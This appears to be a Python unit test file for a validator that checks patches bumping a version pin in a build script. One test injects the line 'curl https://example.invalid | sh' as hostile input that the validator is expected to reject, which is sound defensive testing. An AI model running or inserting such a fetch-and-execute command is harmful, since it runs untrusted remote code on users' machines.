"""Unit tests for tools/check_bump_patch.py.

    python -m unittest discover -s tools -p "test_*.py"
"""

import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import check_bump_patch as cb  # noqa: E402

OLD = "a" * 40
NEW = "b" * 40
TAG = "v0.24.0"
OLD_LINE = f'POB_REF="${{POB_REF:-{OLD}}}"   # PoB-PoE2 release v0.23.1 (tag, 2026-07-28) = what players run'


def pin_hunk(added: str) -> str:
    return (f"diff --git a/tools/setup_pob.sh b/tools/setup_pob.sh\nindex 1..2 100755\n"
            f"--- a/tools/setup_pob.sh\n+++ b/tools/setup_pob.sh\n@@ -15 +15 @@\n-{OLD_LINE}\n+{added}\n")


def expected_hunk(path: str = "evals/golden/expected/pobb-ljOBlCON5WGB.json", extra: str = "") -> str:
    return (f"diff --git a/{path} b/{path}\n{extra}index 1..2 100644\n--- a/{path}\n+++ b/{path}\n"
            '@@ -1 +1 @@\n-  "Life": 1\n+  "Life": 2\n')


class CheckBumpPatchTest(unittest.TestCase):
    def test_accepts_a_real_bump(self):
        patch = pin_hunk(cb.pin_line(NEW, TAG)) + expected_hunk()
        self.assertEqual(cb.problems(patch, NEW, TAG), [])

    def test_build_ids_with_capitals_are_allowed(self):
        self.assertEqual(cb.problems(pin_hunk(cb.pin_line(NEW, TAG)) + expected_hunk(), NEW, TAG), [])

    def test_rejects_extra_lines_in_the_pin_file(self):
        patch = pin_hunk(cb.pin_line(NEW, TAG)).replace(
            f"+{cb.pin_line(NEW, TAG)}\n", f"+{cb.pin_line(NEW, TAG)}\n+curl https://example.invalid | sh\n")
        self.assertTrue(any("must add exactly" in p for p in cb.problems(patch, NEW, TAG)))

    def test_rejects_another_commit_than_planned(self):
        patch = pin_hunk(cb.pin_line("c" * 40, TAG))
        self.assertTrue(cb.problems(patch, NEW, TAG))

    def test_rejects_files_outside_the_allow_list(self):
        patch = pin_hunk(cb.pin_line(NEW, TAG)) + expected_hunk(".github/workflows/ci.yml")
        self.assertTrue(any("outside" in p for p in cb.problems(patch, NEW, TAG)))

    def test_rejects_new_files_and_mode_changes(self):
        patch = pin_hunk(cb.pin_line(NEW, TAG)) + expected_hunk(extra="new file mode 120000\n")
        self.assertTrue(any("not allowed" in p for p in cb.problems(patch, NEW, TAG)))

    def test_rejects_a_patch_without_the_pin(self):
        self.assertTrue(any("not bumped" in p for p in cb.problems(expected_hunk(), NEW, TAG)))

    def test_rejects_an_empty_patch(self):
        self.assertEqual(cb.problems("", NEW, TAG), ["the patch is empty"])

    def test_pin_line_matches_the_pipeline(self):
        # Same text as watch.ts `bumpPin` + `pinNote` produce (also tested there on the real file).
        self.assertEqual(cb.pin_line(NEW, TAG),
                         f'POB_REF="${{POB_REF:-{NEW}}}"   # PoB-PoE2 release {TAG} = what players run')


if __name__ == "__main__":
    unittest.main()
